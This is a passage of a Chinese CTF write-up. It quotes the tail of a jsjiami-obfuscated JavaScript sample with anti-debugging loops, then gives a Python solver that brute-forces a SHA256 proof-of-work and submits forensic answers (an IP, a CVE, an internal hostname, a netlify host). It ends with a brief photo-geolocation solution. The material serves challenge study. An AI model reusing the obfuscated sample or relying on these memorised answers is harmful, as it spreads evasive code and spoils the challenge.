_0x564997===_0x301cd7;},'OzhzV':_0x33a2cc(0x1f4,'L)Lu'),'PmOZj':_0x33a2cc(0x196,'[$(S'),'sAUbV':_0x33a2cc(0x239,'Spg9'),'GQeoY':_0x33a2cc(0x1ce,'0R*f'),'autiy':_0x33a2cc(0x1ba,'XOSh'),'koZJW':_0x33a2cc(0x206,'t!ua'),'MogjA':_0x33a2cc(0x205,'*nJ['),'qnMDW':_0x33a2cc(0x1bb,'n*Ts'),'nXVUy':_0x33a2cc(0x213,'M9KP'),'LXPmB':function(_0x1d8d12,_0x984c46){return _0x1d8d12<_0x984c46;},'vXMee':_0x33a2cc(0x1cc,'!Qo3'),'ZXCao':function(_0x3720e8){return _0x3720e8();},'YNsGT':_0x33a2cc(0x1e3,'YrGO'),'GgRga':_0x33a2cc(0x163,'^pCC'),'LpspE':function(_0x540feb,_0x53fee1){return _0x540feb+_0x53fee1;},'TYnCL':function(_0x9be2db,_0x35b112){return _0x9be2db/_0x35b112;},'VxtQk':_0x33a2cc(0x1b0,']N9a'),'ZiKMN':function(_0x143459,_0x1a9037){return _0x143459%_0x1a9037;},'eFzTI':_0x33a2cc(0x172,'X[kZ'),'fvsPL':function(_0x432770,_0x86b3c8){return _0x432770!==_0x86b3c8;},'eVEtZ':_0x33a2cc(0x186,'YrGO'),'UXMur':function(_0x5f3d7b,_0x451e91){return _0x5f3d7b(_0x451e91);},'RHGsm':function(_0x3ee6ed,_0x3a7b3d){return _0x3ee6ed!==_0x3a7b3d;},'mmnSP':_0x33a2cc(0x1cd,'qiA#')};function _0x187f4f(_0x236119){var _0x162c23=_0x33a2cc,_0x27ac81={'rMkPl':function(_0x50d27d){var _0x29aea6=_0x3e3d;return _0x5a6d64[_0x29aea6(0x23d,'M9KP')](_0x50d27d);}};if(_0x5a6d64[_0x162c23(0x179,'qiA#')](_0x5a6d64[_0x162c23(0x1b2,'7@A8')],_0x5a6d64[_0x162c23(0x223,'DRFK')])){if(_0x5a6d64[_0x162c23(0x222,'k04G')](typeof _0x236119,_0x5a6d64[_0x162c23(0x214,'L)Lu')])){var _0x6a630d=function(){while(!![]){}};return _0x5a6d64[_0x162c23(0x23e,'TF@&')](_0x6a630d);}else{if(_0x5a6d64[_0x162c23(0x1d3,'#c4u')](_0x5a6d64[_0x162c23(0x1be,'ORA9')]('',_0x5a6d64[_0x162c23(0x21b,')TRo')](_0x236119,_0x236119))[_0x5a6d64[_0x162c23(0x212,'j^nA')]],0x1)||_0x5a6d64[_0x162c23(0x185,'UpzS')](_0x5a6d64[_0x162c23(0x228,']N9a')](_0x236119,0x14),0x0)){if(_0x5a6d64[_0x162c23(0x1da,'X[kZ')](_0x5a6d64[_0x162c23(0x219,'fJhn')],_0x5a6d64[_0x162c23(0x204,'ORA9')]))while(!![]){}else debugger;}else{if(_0x5a6d64[_0x162c23(0x168,')TRo')](_0x5a6d64[_0x162c23(0x165,'D]Fd')],_0x5a6d64[_0x162c23(0x1c7,'0R*f')])){var _0x30cece=function(){while(!![]){}};return _0x27ac81[_0x162c23(0x170,'JWFg')](_0x30cece);}else debugger;}}_0x5a6d64[_0x162c23(0x1c4,'[d3G')](_0x187f4f,++_0x236119);}else{var _0x272b1f=_0x5a6d64[_0x162c23(0x1f7,'YrGO')](typeof _0x380ed3,_0x5a6d64[_0x162c23(0x1b4,'!Qo3')])?_0x1dd925:_0x5a6d64[_0x162c23(0x1f2,'ScTl')](typeof _0x1ae0b1,_0x5a6d64[_0x162c23(0x1a7,'0R*f')])&&_0x5a6d64[_0x162c23(0x1ab,'ypEV')](typeof _0x47936f,_0x5a6d64[_0x162c23(0x229,'[$(S')])&&_0x5a6d64[_0x162c23(0x169,'[$(S')](typeof _0x34b1fa,_0x5a6d64[_0x162c23(0x164,'M9KP')])?_0x5cdd6f:this,_0x15c846=_0x272b1f[_0x162c23(0x16c,'nT*h')]=_0x272b1f[_0x162c23(0x182,'KC3!')]||{},_0x391d34=[_0x5a6d64[_0x162c23(0x240,'t!ua')],_0x5a6d64[_0x162c23(0x211,'n*Ts')],_0x5a6d64[_0x162c23(0x1fa,'ypEV')],_0x5a6d64[_0x162c23(0x160,'qiA#')],_0x5a6d64[_0x162c23(0x1f9,'n*Ts')],_0x5a6d64[_0x162c23(0x1c8,'fJhn')],_0x5a6d64[_0x162c23(0x1ad,']N9a')]];for(var _0x404990=0x0;_0x5a6d64[_0x162c23(0x22d,'KC3!')](_0x404990,_0x391d34[_0x162c23(0x218,'X[kZ')]);_0x404990++){var _0x376374=_0x5a6d64[_0x162c23(0x230,'pyi$')][_0x162c23(0x23c,'k04G')]('|'),_0x557c1b=0x0;while(!![]){switch(_0x376374[_0x557c1b++]){case'0':var _0x4a557a=_0x15c846[_0x3911b1]||_0x5d5cf5;continue;case'1':_0x5d5cf5[_0x162c23(0x21e,'ORA9')]=_0x2a9bf8[_0x162c23(0x203,'Spg9')](_0x51fbef);continue;case'2':var _0x3911b1=_0x391d34[_0x404990];continue;case'3':_0x5d5cf5[_0x162c23(0x1e9,'M9KP')]=_0x4a557a[_0x162c23(0x1ec,'ScTl')][_0x162c23(0x17a,'DRFK')](_0x4a557a);continue;case'4':var _0x5d5cf5=_0x1ee7d1[_0x162c23(0x20a,'t!ua')][_0x162c23(0x231,'j^nA')][_0x162c23(0x189,'UpzS')](_0x4a31ff);continue;case'5':_0x15c846[_0x3911b1]=_0x5d5cf5;continue;}break;}}}}try{if(_0x3624b3){if(_0x5a6d64[_0x33a2cc(0x178,'UsZi')](_0x5a6d64[_0x33a2cc(0x1ac,'X[kZ')],_0x5a6d64[_0x33a2cc(0x1fb,'^woW')])){if(_0x1d18ee){var _0x7ab7da=_0x3781a2[_0x33a2cc(0x171,'Y0V*')](_0x20a489,arguments);return _0x570abc=null,_0x7ab7da;}}else return _0x187f4f;}else _0x5a6d64[_0x33a2cc(0x1aa,'fJhn')](_0x187f4f,0x0);}catch(_0xc21d1e){}}var version_ = 'jsjiami.com.v7';
```

可以查到是用来jsjiami.com.v7加密，在微信中搜到这篇文章

<https://mp.weixin.qq.com/s/H4jhSh7KDWM7UiMCYFFzaA>

提到了https://github.com/echo094/decode-js这个项目可以解密

解出来得到最后的答案

![aafc84a4-7835-4745-8f39-13dfcfaf7ab5](./images/08.webp)

最后的exp如下：

```python
import socket
import hashlib
from itertools import product
import string
import re

def find_prefix(target_hash, suffix, max_length=4):
    charset = string.ascii_letters + string.digits
    for length in range(1, max_length + 1):
        for p in product(charset, repeat=length):
            prefix = ''.join(p)
            combined = prefix + suffix
            if hashlib.sha256(combined.encode()).hexdigest() == target_hash:
                return prefix
    return None

def main():
    host = 's1.r3.ret.sh.cn'
    port = xxxxx

    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.connect((host, port))
        buffer = b""

        while True:
            data = s.recv(4096)
            if not data:
                print("[*] Connection closed by remote host")
                break
            buffer += data
            text = buffer.decode(errors='ignore')
            print(text, end='')

            # SHA256 challenge detection
            if "sha256(" in text and "== " in text:
                m = re.search(r"sha256\(XXXX\+([^\)]+)\) == ([0-9a-fA-F]{64})", text)
                if m:
                    suffix = m.group(1)
                    target_hash = m.group(2)
                    print(f"[+] Found challenge: suffix={suffix}, target={target_hash}")
                    prefix = find_prefix(target_hash, suffix)
                    if prefix is not None:
                        print(f"[+] Solved: XXXX = {prefix}")
                        s.sendall((prefix + "\n").encode())
                    else:
                        print("[-] Prefix not found within search limits.")
                        # Send empty response or skip
                        s.sendall(b"\n")
                    buffer = b""

            elif "Q1" in text and "Answer:" in text:
                s.sendall(b"23.05.4\n")
                buffer = b""

            elif "Q2" in text and "Answer:" in text:
                s.sendall(b"156.238.233.47\n")
                buffer = b""

            elif "Q3" in text and "Answer:" in text:
                s.sendall(b"CVE-2022-28927\n")
                buffer = b""

            elif "Q4" in text and "Answer:" in text:
                s.sendall(b"dropbear\n")
                buffer = b""

            elif "Q5" in text and "Answer:" in text:
                s.sendall(b"portal.r3.internal\n")
                buffer = b""

            elif "Q6" in text and "Answer:" in text:
                s.sendall(b"nimble-bonbon-d941a8.netlify.app\n")
                buffer = b""

if __name__ == "__main__":
    main()
```

## Misc

### R3GIRL in Paris

#### 知识点省流

简单的图寻

#### WP

ez图寻，图丢给google就能找到位置是法国巴黎13区

![cc006f19-cad0-4512-abf7-28b2da9b4243](./images/09.webp)

把位置告诉gpt，然后让其帮忙整理即可（最后作者名的顺序换一下）

![](./images/10.webp)
